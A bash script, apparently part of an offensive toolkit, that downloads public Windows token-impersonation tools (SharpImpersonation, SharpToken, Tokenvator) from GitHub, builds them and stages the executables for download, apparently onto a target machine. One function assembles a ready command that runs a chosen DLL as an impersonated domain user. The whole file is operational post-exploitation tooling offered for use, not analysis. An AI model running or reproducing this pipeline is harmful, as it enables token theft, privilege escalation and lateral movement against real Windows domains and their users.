#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")

compile_sharpimpersonation() {
    local url="https://github.com/nicholas-yjtang/SharpImpersonation/archive/refs/heads/main.zip"
    download_git_mainzip "$url" "SharpImpersonation"
    sed -E -i SharpImpersonation/SharpImpersonation/SharpImpersonation.csproj -e 's/v4\.0/v4\.8/g'
    local msbuild_platform="Any CPU"
    #local msbuild_configuration="Debug"
    local msbuild_additional_options+=" /p:PlatformTarget=x64"
    build_windows_msbuild "SharpImpersonation"
    unzip -o "$target_build_dir.zip"
    generate_windows_download "$target_build_dir/SharpImpersonation.exe" "SharpImpersonation.exe"
}

get_sharpimpersonation_commands() {
    local path
    if [[ -z $temp_dir ]]; then
        path="."
    else
        path="$temp_dir"
    fi
    if [[ -z $target_user ]]; then
        echo "Target user is not set"
        return 1
    else
        echo "Target user is set to $target_user"
    fi
    if [[ -z $target_domain ]]; then
        echo "Target domain is not set"
        return 1
    else
        echo "Target domain is set to $target_domain"
    fi
    if [[ -z $dll_name ]]; then
        echo "DLL name is not set"
        return 1
    else
        echo "DLL name is set to $dll_name"
    fi
    local impersonate_user
    impersonate_user="$target_domain\\$target_user"
    local target_path
    if [[ ! -z $temp_dir ]]; then
        target_path="$temp_dir"
    else
        target_path="."
    fi
    echo "$target_path\\SharpImpersonation.exe user:$impersonate_user binary:$target_path\\$(basename $dll_name)"

}

compile_sharptoken() {
    local url="https://github.com/BeichenDream/SharpToken/archive/refs/heads/main.zip"
    download_git_mainzip "$url" "SharpToken"
    sed -E -i SharpToken/SharpToken.csproj -e 's/v2\.0/v4\.8/g'
    local msbuild_platform="Any CPU"
    build_dotnet "SharpToken"
    unzip -o "$target_build_dir.zip"
    generate_windows_download "$target_build_dir/SharpToken.exe" "SharpToken.exe"
}


download_tokenvator() {
    local url="https://github.com/0xbadjuju/Tokenvator/releases/download/3.0.1/Tokenvator.exe"
    wget -q -O "Tokenvator.exe" "$url"
    generate_windows_download "Tokenvator.exe" "Tokenvator.exe"
}

compile_tokenvator() {
    #local url="https://github.com/0xbadjuju/Tokenvator/archive/refs/heads/master.zip"
    local git_url="https://github.com/0xbadjuju/Tokenvator.git"
    git clone --recursive "$git_url"
    local msbuild_platform="x64"
    sed -E -i Tokenvator/Tokenvator/Tokenvator.csproj -e 's/v4\.5/v4\.8/g'
    local msbuild_additional_options=" /p:IncludePath=\"C:\\Program Files (x86)\\Windows Kits\\10\\Include\\10.0.26100.0\\km;C:\\Program Files (x86)\\Windows Kits\\10\\Include\\10.0.26100.0\\shared;C:\\Program Files (x86)\\Windows Kits\\10\\Include\\10.0.26100.0\\um;\$(IncludePath)\""
    msbuild_additional_options+=" /p:LibraryPath=\"C:\\Program Files (x86)\\Windows Kits\\10\\Lib\\10.0.26100.0\\km\\x64;\$(LibraryPath)"
    #msbuild_additional_options+=" /p:DefineConstants=\"AMD64%3B_AMD64_\""
    local msbuild_additional_prebuild_commands="set CL=/D_AMD64_ /DAMD64"
    build_windows_msbuild "Tokenvator"
    unzip -o "$target_build_dir.zip"
    generate_windows_download "$target_build_dir/Tokenvator.exe" "Tokenvator.exe"
}